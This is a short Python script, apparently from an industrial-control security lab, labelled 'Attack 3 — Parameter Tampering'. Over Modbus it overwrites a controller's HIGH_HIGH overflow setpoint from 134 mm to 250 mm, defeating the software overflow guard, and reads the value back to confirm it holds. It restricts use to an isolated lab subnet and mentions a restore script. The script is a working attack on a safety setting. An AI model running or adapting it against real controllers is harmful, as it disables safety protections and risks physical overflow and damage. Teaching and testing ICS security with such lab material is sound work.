#!/usr/bin/env python3
"""
Attack 3 — Parameter Tampering                     [RESULT: SUCCEEDS]

The opposite of Attack 2: write a controller INPUT instead of an output.
The HIGH_HIGH overflow setpoint is a value the controller READS but never
re-asserts, so the write sticks. Raising it from 134 mm to 250 mm defeats
the software overflow guard — an armed/latent attack: a later fill would
pass 134 mm with no software stop, leaving only the hardware float switch.

  Holding reg 4 HIGH_HIGH = 250    (default 134)

MITRE ATT&CK for ICS: T0836 Modify Parameter.

Key contrast with Attack 2: outputs (level) cannot be spoofed by a direct
write; inputs (setpoints) can. The register's role decides whether a write
holds.

RESPONSIBLE USE: isolated LogicLeak lab (192.168.50.0/24) only.
Run restore.py afterwards to put HIGH_HIGH back to 134 mm.
"""
import time
from _mb import client, rw

REG_HIGH_HIGH = 4
TAMPER_MM     = 250


def main():
    c = client()
    if not c.connect():
        print("[!] could not connect to the controller")
        return
    before = rw(c.read_holding_registers, REG_HIGH_HIGH, 1).registers[0]
    print(f"[*] HIGH_HIGH before = {before} mm")
    rw(c.write_register, REG_HIGH_HIGH, TAMPER_MM)
    print(f"[+] wrote HIGH_HIGH = {TAMPER_MM} mm")
    print("[*] reading back 5x — it should persist (overflow guard defeated):")
    for i in range(5):
        r = rw(c.read_holding_registers, REG_HIGH_HIGH, 1)
        print(f"    read {i}: {r.registers[0]} mm")
        time.sleep(0.5)
    c.close()
    print("[*] done — run restore.py to reset HIGH_HIGH to 134 mm")


if __name__ == "__main__":
    main()
